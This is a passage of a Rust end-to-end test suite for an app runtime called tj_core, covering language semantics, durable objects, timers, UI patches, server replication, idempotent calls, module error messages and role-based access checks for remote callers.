//! End-to-end tests: source in, outputs out.

use serde_json::{json, Value as Json};
use std::cell::RefCell;
use std::rc::Rc;
use tj_core::runtime::protocol::{Caller, Effect};
use tj_core::{compile, Input, MemStore, Options, Output, PatchOp, Runtime, Store, Target};

/// A store the test can still read after handing it to a runtime.
#[derive(Clone, Default)]
struct Shared(Rc<RefCell<MemStore>>);

impl Store for Shared {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.borrow_mut().load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.0.borrow_mut().save(key, value)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.borrow_mut().keys(prefix)
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.borrow_mut().remove(key)
    }
}

impl Shared {
    /// A server's `Store::commit`: every write, or none when `fails` refuses one of them.
    fn commit_unless(&self, writes: &[(String, Option<String>)], fails: impl FnMut(&str, &str) -> Option<String>) -> Result<(), String> {
        let mut fails = fails;
        if let Some(e) = writes.iter().find_map(|(k, v)| fails(k, v.as_deref().unwrap_or_default())) {
            return Err(e);
        }
        self.clone().commit(writes)
    }
    /// The pending durable messages, in order.
    fn messages(&self) -> Vec<String> {
        self.0.borrow().data.iter().filter(|(k, _)| k.starts_with("tj:message/")).map(|(_, v)| v.clone()).collect()
    }
}

fn boot_with(src: &str, store: Shared, now: f64) -> (Runtime, Vec<Output>) {
    boot_as(src, store, now, false)
}

fn boot_as(src: &str, store: Shared, now: f64, server: bool) -> (Runtime, Vec<Output>) {
    let program = compile(src).unwrap_or_else(|errs| panic!("{}", errs.iter().map(|e| e.render("test.tj", src)).collect::<Vec<_>>().join("\n")));
    Runtime::boot(program, Box::new(store), Options { render: !server, server, ..Options::new(now, 7) }).unwrap_or_else(|e| panic!("boot: {e}"))
}

fn boot(src: &str) -> Runtime {
    boot_with(src, Shared::default(), 0.0).0
}

fn reply(outputs: &[Output]) -> Result<Json, String> {
    for o in outputs {
        if let Output::Reply { ok, error, .. } = o {
            return match error {
                Some(e) => Err(e.clone()),
                None => Ok(ok.clone().unwrap_or(Json::Null)),
            };
        }
    }
    panic!("no reply in {outputs:?}")
}

fn call(rt: &mut Runtime, now: f64, object: &str, method: &str, args: Json) -> Result<Json, String> {
    let args = args.as_array().cloned().unwrap_or_default();
    reply(&rt.handle(now, Input::Call { object: object.into(), method: method.into(), args, reply: Some(1), call: None, caller: Some(Caller::trusted()) }))
}

/// Runs `body` as a method and returns its result.
fn eval(body: &str) -> Result<Json, String> {
    let src = format!("object T {{\n run() {{\n{body}\n }}\n}}");
    let mut rt = boot(&src);
    call(&mut rt, 0.0, "T/t", "run", json!([]))
}

#[test]
fn arithmetic_strings_and_templates() {
    assert_eq!(eval("return 1 + 2 * 3 - 4 / 2").unwrap(), json!(5));
    assert_eq!(eval("const n = 3; return `n=${n} sq=${n * n}`").unwrap(), json!("n=3 sq=9"));
    assert_eq!(eval("return 'a' + 1 + 2").unwrap(), json!("a12"));
    assert_eq!(eval("return 7 % 3 === 1 && !(1 > 2)").unwrap(), json!(true));
    assert_eq!(eval("return null ?? 'x'").unwrap(), json!("x"));
    assert_eq!(eval("return 0 || 'y'").unwrap(), json!("y"));
}

#[test]
fn closures_capture_by_reference() {
    let body = r#"
        function makeCounter() { let n = 0; return () => { n += 1; return n } }
        const c = makeCounter(); c(); c()
        const fns = []
        for (let i = 0; i < 3; i++) { fns.push(() => i) }
        return [c(), fns.map(f => f())]
    "#;
    assert_eq!(eval(body).unwrap(), json!([3, [0, 1, 2]]));
}

#[test]
fn loops_destructuring_and_spread() {
    let body = r#"
        let total = 0
        for (const { price, qty = 1 } of [{ price: 2, qty: 3 }, { price: 5 }]) { total += price * qty }
        const [a, b] = [10, 20]
        const base = { x: 1, y: 2 }
        const r = { ...base, y: 3, [`k${a}`]: b }
        let w = 0
        while (true) { w++; if (w >= 4) { break } }
        return { total, r, all: [...[1, 2], 3], w }
    "#;
    assert_eq!(eval(body).unwrap(), json!({ "total": 11, "r": { "x": 1, "y": 3, "k10": 20 }, "all": [1, 2, 3], "w": 4 }));
}

#[test]
fn array_and_string_library() {
    let body = r#"
        const xs = [5, 3, 8, 1]
        const sorted = xs.slice(0).sort()
        const desc = xs.slice(0).sort((a, b) => b - a)
        return {
          sorted, desc,
          even: xs.filter(x => x % 2 === 0),
          sum: xs.reduce((s, x) => s + x, 0),
          found: xs.find(x => x > 4),
          idx: xs.indexOf(8),
          words: "a,b,c".split(",").map(s => s.toUpperCase()).join("-"),
          pad: "7".padStart(3, "0"),
          fixed: (2.5).toFixed(2),
          keys: Object.keys({ p: 1, q: 2 }),
          json: JSON.parse(JSON.stringify({ z: [1, "2"] })),
          rounded: Math.round(2.5),
        }
    "#;
    assert_eq!(
        eval(body).unwrap(),
        json!({
            "sorted": [1, 3, 5, 8], "desc": [8, 5, 3, 1], "even": [8], "sum": 17, "found": 5, "idx": 2,
            "words": "A-B-C", "pad": "007", "fixed": "2.50", "keys": ["p", "q"], "json": { "z": [1, "2"] }, "rounded": 3
        })
    );
}

#[test]
fn optional_chaining_and_errors() {
    assert_eq!(eval("const a = { b: null }; return a.b?.c.d ?? 'none'").unwrap(), json!("none"));
    assert_eq!(eval("try { throw new Error('boom') } catch (e) { return e.message }").unwrap(), json!("boom"));
    assert_eq!(eval("try { const x = null; return x.y } catch (e) { return 'caught' }").unwrap(), json!("caught"));
    let err = eval("const x = null; return x.y").unwrap_err();
    assert!(err.contains("cannot read 'y' of null"), "{err}");
    // The type checker rejects `1 - "a"`; values from outside (any) are still checked at runtime.
    assert!(eval("const a = JSON.parse('\"a\"'); return 1 - a").unwrap_err().contains("arithmetic needs numbers"));
}

#[test]
fn recursion_and_runaway_protection() {
    assert_eq!(eval("function fib(n) { return n < 2 ? n : fib(n - 1) + fib(n - 2) } return fib(15)").unwrap(), json!(610));
    assert!(eval("function f() { return f() } return f()").unwrap_err().contains("stack overflow"));
}

const COUNTER: &str = r#"
object Counter {
  count: number = 0
  history: number[] = []

  increment(by: number = 1) {
    this.count += by
    this.history.push(this.count)
    this.emit("changed", { count: this.count })
    return this.count
  }

  later(ms: number) { this.schedule(ms, "increment", 10) }

  @every("1s") tick() { this.count += 100 }

  private secret() { return 42 }
}
"#;

#[test]
fn objects_persist_across_reboots() {
    let store = Shared::default();
    let (mut rt, _) = boot_with(COUNTER, store.clone(), 0.0);
    assert_eq!(call(&mut rt, 1.0, "Counter/main", "increment", json!([2])).unwrap(), json!(2));
    let out = rt.handle(2.0, Input::Call { object: "Counter/main".into(), method: "increment".into(), args: vec![], reply: None, call: None, caller: Some(Caller::trusted()) });
    assert!(out.iter().any(|o| matches!(o, Output::Emit { name, data, .. } if name == "changed" && data == &json!({ "count": 3 }))));
    assert!(out.iter().any(|o| matches!(o, Output::Changed { object, .. } if object == "Counter/main")));
    drop(rt);

    let (mut rt, _) = boot_with(COUNTER, store, 3.0);
    let state = reply(&rt.handle(3.0, Input::Get { object: "Counter/main".into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap();
    assert_eq!(state, json!({ "count": 3, "history": [2, 3] }));
}

#[test]
fn object_encapsulation() {
    let mut rt = boot(COUNTER);
    assert!(call(&mut rt, 0.0, "Counter/a", "secret", json!([])).unwrap_err().contains("private"));
    assert!(call(&mut rt, 0.0, "Counter/a", "nope", json!([])).unwrap_err().contains("no method 'nope'"));
    assert!(call(&mut rt, 0.0, "Ghost/a", "x", json!([])).unwrap_err().contains("no object type named Ghost"));
    let src = format!("{COUNTER}\nobject Hacker {{ poke() {{ Counter.get(\"a\").count = 9 }} }}");
    let mut rt = boot(&src);
    assert!(call(&mut rt, 0.0, "Hacker/h", "poke", json!([])).unwrap_err().contains("only Counter's own methods"));
}

#[test]
fn every_timers_and_durable_alarms() {
    let store = Shared::default();
    let (mut rt, _) = boot_with(COUNTER, store.clone(), 0.0);
    call(&mut rt, 0.0, "Counter/c", "later", json!([5000])).unwrap();
    assert_eq!(rt.next_wake(), Some(1000.0));
    rt.handle(1000.0, Input::Tick);
    rt.handle(2000.0, Input::Tick);
    let state = reply(&rt.handle(2000.0, Input::Get { object: "Counter/c".into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap();
    assert_eq!(state["count"], json!(200));
    drop(rt);

    // After a restart the instance and its pending alarm come back.
    let (mut rt, _) = boot_with(COUNTER, store, 2500.0);
    for t in [3500.0, 4500.0, 5000.0] {
        rt.handle(t, Input::Tick);
    }
    let state = reply(&rt.handle(5000.0, Input::Get { object: "Counter/c".into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap();
    assert_eq!(state["count"], json!(200 + 200 + 10), "two more beats after restart plus the alarm");
}

const APP: &str = r#"
object Todos {
  items: { text: string, done: boolean }[] = []
  draft = ""
  setDraft(t: string) { this.draft = t }
  add() {
    if (this.draft.trim() === "") { return }
    this.items.push({ text: this.draft, done: false })
    this.draft = ""
  }
  toggle(i: number) { this.items[i].done = !this.items[i].done }
}

function Item({ item, onToggle }) {
  return <Row gap={8}>
    <Toggle value={item.done} onChange={onToggle}>{item.text}</Toggle>
  </Row>
}

function App() {
  const todos = Todos.get("main")
  return <Column padding={16}>
    <Text size={20}>Todos ({todos.items.length})</Text>
    <Input id="draft" value={todos.draft} placeholder="What next?" onChange={(t) => todos.setDraft(t)} />
    <Button id="add" onPress={() => todos.add()}>Add</Button>
    {todos.items.map((item, i) => <Item key={i} item={item} onToggle={() => todos.toggle(i)} />)}
    {todos.items.length === 0 && "Nothing yet"}
  </Column>
}
"#;

fn patches(out: &[Output]) -> Vec<PatchOp> {
    out.iter().filter_map(|o| if let Output::Patch { ops } = o { Some(ops.clone()) } else { None }).flatten().collect()
}

#[test]
fn renders_and_reacts_to_ui_events() {
    let (mut rt, boot_out) = boot_with(APP, Shared::default(), 0.0);
    let ops = patches(&boot_out);
    assert!(ops.iter().any(|op| matches!(op, PatchOp::Create { kind, props, .. } if kind == "Text" && props["text"] == json!("Todos (0)"))));
    assert!(ops.iter().any(|op| matches!(op, PatchOp::Create { kind, props, .. } if kind == "Text" && props["text"] == json!("Nothing yet"))));

    let ui = |target: Target, event: &str, value: Json| Input::Ui { target, event: event.into(), value, reply: Some(1) };
    reply(&rt.handle(1.0, ui(Target::Id { id: "draft".into() }, "onChange", json!("Buy milk")))).unwrap();
    let out = rt.handle(2.0, ui(Target::Id { id: "add".into() }, "onPress", Json::Null));
    reply(&out).unwrap();
    let ops = patches(&out);
    assert!(ops.iter().any(|op| matches!(op, PatchOp::Update { props, .. } if props.get("text") == Some(&json!("Todos (1)")))));
    assert!(ops.iter().any(|op| matches!(op, PatchOp::Create { kind, props, .. } if kind == "Toggle" && props["text"] == json!("Buy milk"))));

    let out = rt.handle(3.0, ui(Target::Text { text: "Buy milk".into() }, "onChange", json!(true)));
    reply(&out).unwrap();
    let snapshot = reply(&rt.handle(4.0, Input::Inspect { reply: Some(1) })).unwrap();
    assert_eq!(snapshot["objects"][0]["state"]["items"][0]["done"], json!(true));
    assert_eq!(snapshot["tree"][0]["kind"], json!("Column"));
}

#[test]
fn fetch_suspends_and_resumes() {
    let src = r#"
    object Weather {
      temp: number | null = null
      error = ""
      async load(city: string) {
        try {
          const res = await fetch(`https://api.example.com/w?city=${city}`, { headers: { accept: "application/json" } })
          if (!res.ok) { throw new Error(`status ${res.status}`) }
          const data = await res.json()
          this.temp = data.temp
          return this.temp
        } catch (e) {
          this.error = e.message
          return null
        }
      }
    }
    "#;
    let mut rt = boot(src);
    let out = rt.handle(0.0, Input::Call { object: "Weather/w".into(), method: "load".into(), args: vec![json!("Oslo")], reply: Some(9), call: None, caller: Some(Caller::trusted()) });
    let (id, url) = out
        .iter()
        .find_map(|o| match o {
            Output::Effect { id, effect: Effect::Http { url, .. } } => Some((*id, url.clone())),
            _ => None,
        })
        .expect("an http effect");
    assert_eq!(url, "https://api.example.com/w?city=Oslo");
    assert!(!out.iter().any(|o| matches!(o, Output::Reply { .. })), "reply waits for the effect");

    let out = rt.handle(1.0, Input::EffectDone { id, ok: Some(json!({ "status": 200, "headers": {}, "body": "{\"temp\": 21.5}" })), error: None, field: None, unreachable: false });
    assert_eq!(reply(&out).unwrap(), json!(21.5));

    let out = rt.handle(2.0, Input::Call { object: "Weather/w".into(), method: "load".into(), args: vec![json!("X")], reply: Some(10), call: None, caller: Some(Caller::trusted()) });
    let id = out.iter().find_map(|o| if let Output::Effect { id, .. } = o { Some(*id) } else { None }).unwrap();
    let out = rt.handle(3.0, Input::EffectDone { id, ok: None, error: Some("network down".into()), field: None, unreachable: false });
    assert_eq!(reply(&out).unwrap(), Json::Null);
    let state = reply(&rt.handle(4.0, Input::Get { object: "Weather/w".into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap();
    assert_eq!(state["error"], json!("network down"));
}

#[test]
fn random_is_deterministic_per_seed() {
    let src = "object R { roll() { return Math.random() } }";
    let a = call(&mut boot(src), 0.0, "R/r", "roll", json!([])).unwrap();
    let b = call(&mut boot(src), 0.0, "R/r", "roll", json!([])).unwrap();
    assert_eq!(a, b);
}

const CHAT: &str = r#"
type Msg = { author: string, text: string }

@server object Room {
  messages: Msg[] = []
  post(author: string, text: string): number {
    this.messages.push({ author, text })
    return this.messages.length
  }
  private clear() { this.messages = [] }
}

object Me { name = "ana" }

function App() {
  const room = Room.get("lobby")
  return <Column>
    {room.messages.map((m, i) => <Text key={i}>{m.author}: {m.text}</Text>)}
    <Button id="send" onPress={() => room.post(Me.get("me").name, "hi")}>Send</Button>
  </Column>
}
"#;

#[test]
fn server_objects_replicate_to_devices() {
    let (mut server, _) = boot_as(CHAT, Shared::default(), 0.0, true);
    let device_store = Shared::default();
    let (mut device, out) = boot_as(CHAT, device_store.clone(), 0.0, false);
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, .. } if object == "Room/lobby")));

    // Pressing the button asks the host to call the server instead of running the method here.
    let out = device.handle(1.0, Input::Ui { target: Target::Id { id: "send".into() }, event: "onPress".into(), value: Json::Null, reply: None });
    let (id, (object, method, args)) = out
        .iter()
        .find_map(|o| match o {
            Output::Effect { id, effect: Effect::Call { object, method, args, .. } } => Some((*id, (object.clone(), method.clone(), args.clone()))),
            _ => None,
        })
        .expect("a server call");
    assert_eq!((object.as_str(), method.as_str(), &args), ("Room/lobby", "post", &vec![json!("ana"), json!("hi")]));

    // The server runs it, persists it, and reports the change.
    let out = server.handle(2.0, Input::Call { object, method, args, reply: Some(1), call: None, caller: Some(Caller::trusted()) });
    assert_eq!(reply(&out).unwrap(), json!(1));
    let state = out
        .iter()
        .find_map(|o| match o {
            Output::Changed { object, state, .. } if object == "Room/lobby" => Some(state.clone()),
            _ => None,
        })
        .expect("a change to broadcast");

    // The host relays the result and the change; the device re-renders from its replica.
    device.handle(3.0, Input::EffectDone { id, ok: Some(json!(1)), error: None, field: None, unreachable: false });
    let out = device.handle(3.0, Input::Sync { object: "Room/lobby".into(), state, seq: None });
    assert!(patches(&out).iter().any(|op| matches!(op, PatchOp::Create { props, .. } if props.get("text") == Some(&json!("ana: hi")))));

    // Replicas never run methods locally.
    assert!(call(&mut device, 4.0, "Room/lobby", "post", json!(["x", "y"])).unwrap_err().contains("lives on the server"));

    // The replica is cached, so the device shows it when it starts offline.
    let (mut again, _) = boot_as(CHAT, device_store, 5.0, false);
    let cached = reply(&again.handle(5.0, Input::Get { object: "Room/lobby".into(), reply: Some(1), caller: Some(Caller::trusted()) })).unwrap();
    assert_eq!(cached["messages"][0]["text"], json!("hi"));
}

#[test]
fn change_numbers_order_replicas_and_resume_streams() {
    let post = |text: &str| Input::Call { object: "Room/lobby".into(), method: "post".into(), args: vec![json!("ana"), json!(text)], reply: Some(1), call: None, caller: Some(Caller::trusted()) };
    let changed = |out: Vec<Output>| {
        out.into_iter()
            .find_map(|o| match o {
                Output::Changed { object, state, seq } if object == "Room/lobby" => Some((state, seq)),
                _ => None,
            })
            .expect("a change")
    };
    let server_store = Shared::default();
    let (mut server, _) = boot_as(CHAT, server_store.clone(), 1.0, true);
    let first = changed(server.handle(2.0, post("one")));
    let second = changed(server.handle(3.0, post("two")));
    assert!(second.1 > first.1, "every change gets a larger number");

    // A restarted server keeps counting up, even if its clock went back.
    let (mut server, _) = boot_as(CHAT, server_store, 0.0, true);
    let third = changed(server.handle(4.0, post("three")));
    assert!(third.1 > second.1);

    // Resuming a stream: only the objects changed after the client's number come back.
    let lobby = vec!["Room/lobby".to_string(), "Nope/x".to_string()];
    assert!(server.changed_unless(&lobby, |_, seq| seq <= third.1).is_empty());
    let resumed = server.changed_unless(&lobby, |_, seq| seq <= second.1);
    assert!(matches!(&resumed[..], [Output::Changed { seq, .. }] if *seq == third.1), "{resumed:?}");

    // A replica ignores states older than its own, so late deliveries never go back in time.
    let device_store = Shared::default();
    let (mut device, _) = boot_as(CHAT, device_store.clone(), 0.0, false);
    device.handle(5.0, Input::Sync { object: "Room/lobby".into(), state: third.0, seq: Some(third.1) });
    device.handle(5.0, Input::Sync { object: "Room/lobby".into(), state: first.0, seq: Some(first.1) });
    assert_eq!(state(&mut device, 6.0, "Room/lobby")["messages"].as_array().map(Vec::len), Some(3));

    // The cached replica keeps its number, so after a restart the host resumes from there.
    let (_, out) = boot_as(CHAT, device_store, 7.0, false);
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, seq } if object == "Room/lobby" && *seq == third.1)), "{out:?}");
}

const BOARD: &str = r#"
@server object Board {
  notes: string[] = []
  add(text: string): number {
    this.notes.push(text)
    return this.notes.length
  }
  async slow(text: string) {
    await fetch("https://example.com/slow")
    return this.add(text)
  }
}

object Me {
  last: string = ""
  async note(text: string) {
    const n = await Board.get("b").add(text)
    this.last = text + " #" + n
  }
}

function App() {
  return <Text>{Me.get("me").last}</Text>
}
"#;

/// Server calls a device asks its host to make: (effect id, call id, args).
fn server_calls(out: &[Output]) -> Vec<(u32, String, Json)> {
    out.iter()
        .filter_map(|o| match o {
            Output::Effect { id, effect: Effect::Call { call, args, .. } } => Some((*id, call.clone(), json!(args))),
            _ => None,
        })
        .collect()
}

fn note(text: &str) -> Input {
    Input::Call { object: "Me/me".into(), method: "note".into(), args: vec![json!(text)], reply: None, call: None, caller: Some(Caller::trusted()) }
}

fn answered(id: u32, ok: Json) -> Input {
    Input::EffectDone { id, ok: Some(ok), error: None, field: None, unreachable: false }
}

#[test]
fn device_calls_wait_out_outages_in_order_and_survive_restarts() {
    // The caller's await gets the server's answer.
    let (mut device, _) = boot_as(BOARD, Shared::default(), 0.0, false);
    let sent = server_calls(&device.handle(0.0, note("x")));
    device.handle(10.0, answered(sent[0].0, json!(7)));
    assert_eq!(state(&mut device, 20.0, "Me/me")["last"], json!("x #7"));

    let store = Shared::default();
    let (mut device, _) = boot_as(BOARD, store.clone(), 0.0, false);
    let first = server_calls(&device.handle(1000.0, note("one")));
    assert_eq!(first.len(), 1);
    assert!(server_calls(&device.handle(1000.0, note("two"))).is_empty(), "calls to one object go one at a time, in order");

    // Unreachable: the app sees no error, and the call is retried later with the same id.
    let out = device.handle(2000.0, Input::EffectDone { id: first[0].0, ok: None, error: Some("offline".into()), field: None, unreachable: true });
    assert!(server_calls(&out).is_empty() && !out.iter().any(|o| matches!(o, Output::Error { .. })), "{out:?}");
    let retry = server_calls(&device.handle(3000.0, Input::Tick));
    assert_eq!((retry.len(), &retry[0].1), (1, &first[0].1), "a retry keeps its call id");

    // Unreachable again; the backoff doubles, but the host's `online` sends it at once.
    device.handle(3100.0, Input::EffectDone { id: retry[0].0, ok: None, error: Some("offline".into()), field: None, unreachable: true });
    assert!(server_calls(&device.handle(3200.0, Input::Tick)).is_empty(), "still backing off");
    let now = server_calls(&device.handle(3300.0, Input::Online));
    assert_eq!((now.len(), &now[0].1), (1, &first[0].1));

    // Restarted before the server answered: the outbox survives, with the same ids, in order.
    // It is held until the first input, which might say another user signed in.
    let (mut device, out) = boot_as(BOARD, store, 4000.0, false);
    assert!(server_calls(&out).is_empty(), "held at boot");
    let resent = server_calls(&device.handle(4000.0, Input::Tick));
    assert_eq!((resent.len(), &resent[0].1, &resent[0].2), (1, &first[0].1, &json!(["one"])));
    let waiting = reply(&device.handle(4000.0, Input::Inspect { reply: Some(1) })).unwrap()["outbox"].clone();
    assert_eq!(waiting.as_array().map(Vec::len), Some(2), "automation sees what is waiting");

    // The server answers; the next call goes out.
    let next = server_calls(&device.handle(5000.0, answered(resent[0].0, json!(1))));
    assert_eq!((next.len(), &next[0].2), (1, &json!(["two"])));
    assert_ne!(next[0].1, first[0].1);
}

#[test]
fn calls_with_an_id_run_once_even_after_restarts_and_while_running() {
    let add = |call: &str, reply: u64| Input::Call { object: "Board/b".into(), method: "add".into(), args: vec![json!("one")], reply: Some(reply), call: Some(call.into()), caller: Some(Caller::trusted()) };
    let changed = |out: &[Output]| out.iter().any(|o| matches!(o, Output::Changed { .. }));
    let store = Shared::default();
    let (mut server, _) = boot_as(BOARD, store.clone(), 0.0, true);
    let out = server.handle(1.0, add("d-1", 1));
    assert_eq!((reply(&out), changed(&out)), (Ok(json!(1)), true));

    // A retry gets the first result; nothing runs again and nothing is broadcast.
    let out = server.handle(2.0, add("d-1", 2));
    assert_eq!((reply(&out), changed(&out)), (Ok(json!(1)), false));

    // Also after a restart: the record was saved with the state.
    let (mut server, _) = boot_as(BOARD, store, 3.0, true);
    assert_eq!(reply(&server.handle(3.0, add("d-1", 3))), Ok(json!(1)));
    assert_eq!(state(&mut server, 3.0, "Board/b")["notes"], json!(["one"]));

    // A repeat that arrives while the first is still running waits for its result.
    let slow = |reply: u64| Input::Call { object: "Board/b".into(), method: "slow".into(), args: vec![json!("two")], reply: Some(reply), call: Some("d-2".into()), caller: Some(Caller::trusted()) };
    let out = server.handle(4.0, slow(4));
    let fetch = out.iter().find_map(|o| if let Output::Effect { id, .. } = o { Some(*id) } else { None }).expect("a fetch");
    let out = server.handle(5.0, slow(5));
    assert!(!out.iter().any(|o| matches!(o, Output::Reply { .. } | Output::Effect { .. })), "the repeat waits: {out:?}");
    let out = server.handle(6.0, answered(fetch, json!({ "status": 200, "headers": {}, "body": "" })));
    let replies: Vec<(u64, Option<Json>)> = out.iter().filter_map(|o| if let Output::Reply { reply, ok, .. } = o { Some((*reply, ok.clone())) } else { None }).collect();
    assert_eq!(replies, vec![(4, Some(json!(2))), (5, Some(json!(2)))]);
    assert_eq!(state(&mut server, 7.0, "Board/b")["notes"], json!(["one", "two"]));
}

/// A bundle of app files, entry first.
fn files(list: &[(&str, &str)]) -> String {
    tj_core::modules::bundle(&list.iter().map(|(n, s)| (n.to_string(), s.to_string())).collect::<Vec<_>>())
}

/// Compile errors of a bundle, rendered as the CLI shows them.
fn errors(src: &str) -> String {
    compile(src).err().map(|errs| errs.iter().map(|e| e.render("demo/app.tj", src)).collect::<Vec<_>>().join("\n")).unwrap_or_default()
}

#[test]
fn apps_can_be_split_into_files() {
    let src = files(&[
        ("app.tj", "import { Shop } from \"./shop\"\nimport { money } from \"./lib/format\"\nfunction App() {\n  return <Text>{money(Shop.get(\"s\").total)}</Text>\n}\n"),
        ("shop.tj", "import { TAX } from \"./lib/format\"\nexport object Shop {\n  total: number = 0\n  buy(price: number) { this.total += price * (1 + TAX) }\n}\n"),
        ("lib/format.tj", "export const TAX = 0.5\nexport function money(n: number): string { return \"$\" + n.toFixed(2) }\nexport function fail() { throw new Error(\"boom\") }\n"),
    ]);
    let (mut rt, out) = boot_with(&src, Shared::default(), 0.0);
    assert!(patches(&out).iter().any(|op| matches!(op, PatchOp::Create { props, .. } if props.get("text") == Some(&json!("$0.00")))));
    call(&mut rt, 1.0, "Shop/s", "buy", json!([10])).unwrap();
    assert_eq!(state(&mut rt, 2.0, "Shop/s")["total"], json!(15));

    // Runtime errors point at the right file and line.
    let failing = files(&[("app.tj", "import { fail } from \"./lib/format\"\nobject T {\n  run() { fail() }\n}\n"), ("lib/format.tj", "export function fail() {\n  throw new Error(\"boom\")\n}\n")]);
    let mut rt = boot(&failing);
    let out = rt.handle(1.0, Input::Call { object: "T/t".into(), method: "run".into(), args: vec![], reply: None, call: None, caller: Some(Caller::trusted()) });
    let trace = out.iter().find_map(|o| if let Output::Error { trace, .. } = o { Some(trace.join(" ")) } else { None }).expect("an error");
    assert!(trace.contains("lib/format.tj:2:") && trace.contains("app.tj:3:"), "{trace}");
}

#[test]
fn module_mistakes_say_how_to_fix_them() {
    let shop = ("shop.tj", "export object Shop { total: number = 0 }\nfunction helper() { return 1 }\n");
    let e = errors(&files(&[("app.tj", "function App() { return <Text>{String(Shop.get(\"s\").total)}</Text> }\n"), shop]));
    assert!(e.contains("demo/app.tj:1:") && e.contains("'Shop' is declared in shop.tj") && e.contains("add import { Shop } from \"./shop\""), "{e}");

    let e = errors(&files(&[("app.tj", "import { helper } from \"./shop\"\n"), shop]));
    assert!(e.contains("shop.tj does not export 'helper'") && e.contains("add `export` before its declaration in shop.tj"), "{e}");

    let e = errors(&files(&[("app.tj", "import { Shop } from \"./shops\"\n"), shop]));
    assert!(e.contains("no file shops.tj") && e.contains("did you mean \"./shop\"?"), "{e}");

    let e = errors(&files(&[("app.tj", "import { Shop } from \"./shop\"\nfunction helper() { return 2 }\n"), shop]));
    assert!(e.contains("'helper' is already declared in") && e.contains("rename one"), "{e}");

    let e = errors(&files(&[("app.tj", "type Line = { a: number }\n"), ("b.tj", "type Line = { b: string }\n")]));
    assert!(e.contains("type 'Line' is already declared in app.tj"), "types share one namespace too: {e}");

    let e = errors(&files(&[("app.tj", "x"), ("lib/bad.tj", "const a = 1\nconst b = \n")]));
    assert!(e.contains("demo/lib/bad.tj:"), "errors name the file they are in: {e}");

    for (src, hint) in [
        ("export default function App() {}\n", "export the declaration by name"),
        ("import Shop from \"./shop\"\n", "use named imports"),
        ("import { Shop as S } from \"./shop\"\n", "import it by its own name"),
        ("import { Shop } from \"lodash\"\n", "packages are not supported"),
        ("import { Shop } from \"./shop.tj\"\n", "write \"./cart\" for cart.tj"),
        ("const a = 1\nexport { a }\n", "put `export` before the declaration"),
    ] {
        let e = errors(&files(&[("app.tj", src), shop]));
        assert!(e.contains(hint), "{src}: {e}");
    }
}

const GUARDED: &str = r#"
@server @read("anyone") object Board {
  notes: string[] = []
  by: string[] = []
  lastTick: string = ""
  @allow("anyone") add(text: string) {
    this.notes.push(text)
    this.by.push(caller.id)
  }
  @allow("staff") clear() { this.notes = [] }
  @allow("signedIn") later(ms: number) { this.schedule(ms, "stamp") }
  @allow("anyone") async slow() {
    await fetch("https://example.com/slow")
    this.by.push("slow:" + caller.id)
  }
  private stamp() { this.by.push("alarm:" + caller.id) }
  @every("1s") tick() { this.lastTick = caller.id }
  tidy() { this.notes = [] }
}

@server @read("owner") object Inbox {
  items: string[] = []
  @allow("owner") put(item: string) { this.items.push(item) }
}

@server object Ledger { total: number = 0 }
"#;

/// A remote caller: `id` empty for anonymous.
fn who(id: &str, roles: &[&str]) -> Option<Caller> {
    Some(Caller::Remote { id: id.into(), roles: roles.iter().map(|r| r.to_string()).collect() })
}

fn call_as(rt: &mut Runtime, now: f64, object: &str, method: &str, args: Json, caller: Option<Caller>) -> Result<Json, (Option<u16>, String)> {
    let args = args.as_array().cloned().unwrap_or_default();
    let out = rt.handle(now, Input::Call { object: object.into(), method: method.into(), args, reply: Some(1), call: None, caller });
    for o in out {
        if let Output::Reply { ok, error, status, .. } = o {
            return match error {
                Some(e) => Err((status, e)),
                None => Ok(ok.unwrap_or(Json::Null)),
            };
        }
    }
    panic!("no reply")
}

fn server(src: &str, explain: bool) -> Runtime {
    let program = compile(src).unwrap_or_else(|e| panic!("{}", e[0].message));
    Runtime::boot(program, Box::new(Shared::default()), Options { server: true, render: false, explain, ..Options::new(0.0, 7) }).unwrap().0
}

#[test]
fn remote_callers_get_only_what_the_rules_allow() {
    let mut rt = server(GUARDED, false);
    let anon = || who("", &[]);
    assert_eq!(call_as(&mut rt, 1.0, "Board/main", "add", json!(["hi"]), anon()), Ok(Json::Null));
    assert_eq!(state(&mut rt, 2.0, "Board/main")["by"], json!([""]), "`caller` is the remote caller");

    // Refusals look the same for a missing rule, a private method, an unknown method or class,
    // and they come with status 403 and no details on a real server.
    for (object, method) in [("Board/main", "tidy"), ("Board/main", "stamp"), ("Board/main", "nope"), ("Nope/x", "add"), ("Board/main", "clear")] {
        assert_eq!(call_as(&mut rt, 3.0, object, method, json!([]), anon()), Err((Some(403), "not allowed".into())), "{object}.{method}");
    }
    assert_eq!(call_as(&mut rt, 3.0, "Board/main", "clear", json!([]), who("key:sync", &["staff"])), Ok(Json::Null), "roles");
    assert!(call_as(&mut rt, 3.0, "Board/main", "later", json!([10]), anon()).is_err(), "signedIn needs a credential");

    // Reading follows @read; objects without it cannot be read remotely, and refused reads
    // load nothing.
    let get = |rt: &mut Runtime, object: &str, caller: Option<Caller>| {
        let out = rt.handle(4.0, Input::Get { object: object.into(), reply: Some(1), caller });
        out.iter().find_map(|o| if let Output::Reply { status, error, .. } = o { Some((*status, error.is_none())) } else { None }).unwrap()
    };
    assert_eq!(get(&mut rt, "Board/main", anon()), (None, true));
    assert_eq!(get(&mut rt, "Ledger/main", anon()), (Some(403), false));
    assert_eq!(get(&mut rt, "Inbox/user:ana", who("user:bo", &[])), (Some(403), false), "owner only");
    assert_eq!(get(&mut rt, "Inbox/user:ana", who("user:ana", &[])), (None, true));
    assert_eq!(call_as(&mut rt, 5.0, "Inbox/user:ana", "put", json!(["x"]), who("user:bo", &[])).unwrap_err().0, Some(403));
    assert!(call_as(&mut rt, 5.0, "Inbox/user:ana", "put", json!(["x"]), who("user:ana", &[])).is_ok());

    // A server refuses requests that do not say who is calling: forgetting fails closed.
